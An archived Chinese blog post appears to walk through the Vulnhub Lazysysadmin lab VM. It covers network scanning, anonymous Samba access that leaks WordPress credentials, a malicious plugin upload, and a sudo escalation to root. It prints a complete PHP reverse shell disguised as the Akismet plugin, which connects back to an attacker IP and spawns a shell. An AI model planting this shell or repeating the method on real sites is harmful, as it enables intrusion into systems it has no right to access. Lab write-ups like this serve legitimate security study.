---
title: Vulnhub-Lazysysadmin复现
author: B1ue_M00n
blog_name: xiaofuc's Blog
blog_url: https://xiaofuc.github.io/
source_url: https://xiaofuc.github.io/2025/03/06/Vulnhub-Lazysysadmin%E5%A4%8D%E7%8E%B0
published_at: '2025-03-06'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 渗透测试
summary: 盲打部分信息搜集经典扫C段： 1sudo nmap -sn 61.139.2.0/24 定位到目标IP 扫端口： 1sudo nmap --min-rate 10000 -p- 61.139.2.130 扫目录： 1python
  dirsearch.py -u http://61.139.2.130/ -t 10000...
license: 版权归原作者所有
content_hash: sha256:b61ddc904a1e536dec73c89d3c47736e56420ff40db942e8eb589d5d23f7594b
---

> **原文标题**：Vulnhub-Lazysysadmin复现
> **作者 / 博客**：B1ue_M00n（[xiaofuc's Blog](https://xiaofuc.github.io/)）
> **原文链接**：<https://xiaofuc.github.io/2025/03/06/Vulnhub-Lazysysadmin%E5%A4%8D%E7%8E%B0>
> **发布日期**：2025-03-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 盲打部分

## 信息搜集

经典扫C段：

```
sudo nmap -sn 61.139.2.0/24
```

![](./images/01.webp)

定位到目标IP

扫端口：

```
sudo nmap --min-rate 10000 -p- 61.139.2.130
```

![](./images/02.webp)

扫目录：

```
python dirsearch.py -u http://61.139.2.130/ -t 100000
```

我第一次知道这个dirsearch是可以用-t参数加线程的，为了方便我直接开100000

![](./images/03.webp)

### Web信息

#### 杂七杂八的路径

##### /robots.txt

```
User-agent: *
Disallow: /old/
Disallow: /test/
Disallow: /TR2/
Disallow: /Backnode_files/
```

##### /test

![](./images/04.webp)

什么鬼，给了个Apache的版本其他没用

##### /old

同上

##### /TR2

![](./images/05.webp)

##### /Backnode_files

这里面有很多东西

![](./images/06.webp)

但仔细翻翻都是些前端文件。

#### Phpinfo

dir之前爆出来的：/info.php

出现了phpinfo。

![](./images/07.webp)

还有一大坨Disable_functions

#### phpmyadmin

/phpmyadmin路由下存在一个登录窗口。

![](./images/08.webp)

#### /wordpress/wp-login.php

![](./images/09.webp)

又一个登录框

## Web渗透

我在想办法获取phpmyadmin的版本信息，好，卡住了。

# 看wp

## Samba渗透

Samba是Linux系统中实现SMB协议的一个软件。

我们先用工具扫Samba中有什么文件：

![](./images/10.webp)

关注到share$文件夹。

尝试进行连接，发现不用密码：

![](./images/11.webp)

把上面能下载的东西下载下来：(get xxx) (mget *.*)

![](./images/12.webp)

在里面看到wordpress文件夹，把例如config.php（泄露数据库账户或者密码）或者license.txt（可能可以看到wordpress版本而利用漏洞）等文件下载下来。

### todolist.txt

![](./images/13.webp)

### license.txt

巨长一坨，目前没看到版本号，这里直接略过。

### deets.txt（密码）

疑似泄露了什么密码

![](./images/14.webp)

### wp-config.php（数据库密码）

### ![](./images/15.webp)

![](./images/16.webp)

## WordPress渗透

在[/wordpress/wp-login.php](http://61.139.2.130/wordpress/wp-login.php)路由下有一个登录框：

![](./images/17.webp)

直接尝试刚才wp-config中的账户和密码，成功登录。

在Plugins中有一个Add New选项，里面可以上传Plugin，想到可以传一个马进去：

![](./images/18.webp)

![](./images/19.webp)

这里似乎不能直接传入.php文件，需要传入一个zip文件，我们压缩一下就好？

发现还是不成功，检查一下Editor那边，发现php的插件都有些固定格式，我们可以伪装一下：

![](./images/20.webp)

我把这些注释加上去，再试试。

![](./images/21.webp)

六六六，盐都不带盐。

我这里苦于不知道把文件传进哪儿去了，我正想再传一次抓个包的时候，报错里面竟然显示了：

![](./images/22.webp)

666开桂了。

我这里想弹shell但是不知道为什么弹补上，所以我索性直接用system命令在这个脚本上执行了。

![](./images/23.webp)

这里的权限还是比较低。

还记得我们之前有一个12345的弱密码没用上吗，这里可以猜测这个Linux系统中还有别的用户，密码可能就是这个。

直接读/home目录下的文件：

![](./images/24.webp)

果然有一个togie用户，我们用su命令切换到她。

发现问题了：

su命令只能在交互式的终端中使用。

我后来看了视频，发现这里反弹Shell只能写在php脚本里面，不能在system函数中执行命令来弹…

```php
<?php
  /**
 * @package Akismet
 */
  /*
Plugin Name: Akismet Anti-Spam
Plugin URI: https://akismet.com/
Description: Used by millions, Akismet is quite possibly the best way in the world to <strong>protect your blog from spam</strong>. It keeps your site protected even while you sleep. To get started: activate the Akismet plugin and then go to your Akismet Settings page to set up your API key.
Version: 3.3.3
Author: Automattic
Author URI: https://automattic.com/wordpress-plugins/
License: GPLv2 or later
Text Domain: akismet
*/

  /*
This program is free software; you can redistribute it and/or
modify it under the terms of the GNU General Public License
as published by the Free Software Foundation; either version 2
of the License, or (at your option) any later version.

This program is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
GNU General Public License for more details.

You should have received a copy of the GNU General Public License
along with this program; if not, write to the Free Software
Foundation, Inc., 51 Franklin Street, Fifth Floor, Boston, MA  02110-1301, USA.

Copyright 2005-2015 Automattic, Inc.
*/

  // Make sure we don't expose any info if called directly

  set_time_limit (0);
$VERSION = "1.0";
$ip = '61.139.2.128';  // CHANGE THIS
$port = 1234;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

//
// Daemonise ourself if possible to avoid zombies later
//

// pcntl_fork is hardly ever available, but will allow us to daemonise
// our php process and avoid zombies.  Worth a try...
if (function_exists('pcntl_fork')) {
  // Fork and have the parent process exit
  $pid = pcntl_fork();

  if ($pid == -1) {
    printit("ERROR: Can't fork");
    exit(1);
  }

  if ($pid) {
    exit(0);  // Parent exits
  }

  // Make the current process a session leader
  // Will only succeed if we forked
  if (posix_setsid() == -1) {
    printit("Error: Can't setsid()");
    exit(1);
  }

  $daemon = 1;
} else {
  printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

// Change to a safe directory
chdir("/");

// Remove any umask we inherited
umask(0);

//
// Do the reverse shell...
//

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
  printit("$errstr ($errno)");
  exit(1);
}

// Spawn shell process
$descriptorspec = array(
  0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
  1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
  2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
  printit("ERROR: Can't spawn shell");
  exit(1);
}

  // Set everything to non-blocking
// Reason: Occsionally reads will block, even though stream_select tells us they won't
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
    // Check for end of TCP connection
    if (feof($sock)) {
        printit("ERROR: Shell connection terminated");
        break;
    }

    // Check for end of STDOUT
    if (feof($pipes[1])) {
        printit("ERROR: Shell process terminated");
        break;
    }

    // Wait until a command is end down $sock, or some
    // command output is available on STDOUT or STDERR
    $read_a = array($sock, $pipes[1], $pipes[2]);
    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

    // If we can read from the TCP socket, send
    // data to process's STDIN
    if (in_array($sock, $read_a)) {
        if ($debug) printit("SOCK READ");
        $input = fread($sock, $chunk_size);
        if ($debug) printit("SOCK: $input");
        fwrite($pipes[0], $input);
    }

    // If we can read from the process's STDOUT
    // send data down tcp connection
    if (in_array($pipes[1], $read_a)) {
        if ($debug) printit("STDOUT READ");
        $input = fread($pipes[1], $chunk_size);
        if ($debug) printit("STDOUT: $input");
        fwrite($sock, $input);
    }

    // If we can read from the process's STDERR
    // send data down tcp connection
    if (in_array($pipes[2], $read_a)) {
        if ($debug) printit("STDERR READ");
        $input = fread($pipes[2], $chunk_size);
        if ($debug) printit("STDERR: $input");
        fwrite($sock, $input);
    }
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

// Like print, but does nothing if we've daemonised ourself
// (I can't figure out how to redirect STDOUT like a proper daemon)
function printit ($string) {
    if (!$daemon) {
        print "$string\n";
    }
}

?>
```

成功连接：

![](./images/25.webp)

![](./images/26.webp)

权限很低

发现还是无法直接用su切换到togie

![](./images/27.webp)

后来我搜了一下才知道，问题出在这里。

刚开始反弹Shell建立连接时，回显了：

![](./images/28.webp)

![](./images/29.webp)

解决办法有：

![](./images/30.webp)

办法一失败，尝试办法二：

![](./images/31.webp)

python -c命令可以正常运行

![](./images/32.webp)

成功连接。

密码是12345，前面已知晓。

![](./images/33.webp)

sudo -l发现sudo状态下可以运行所有命令

![](./images/34.webp)

直接用sudo开一个终端，即是root权限：

![](./images/35.webp)

查看/root目录下有什么东西，发现凭证proof.txt，渗透完成。

![](./images/36.webp)
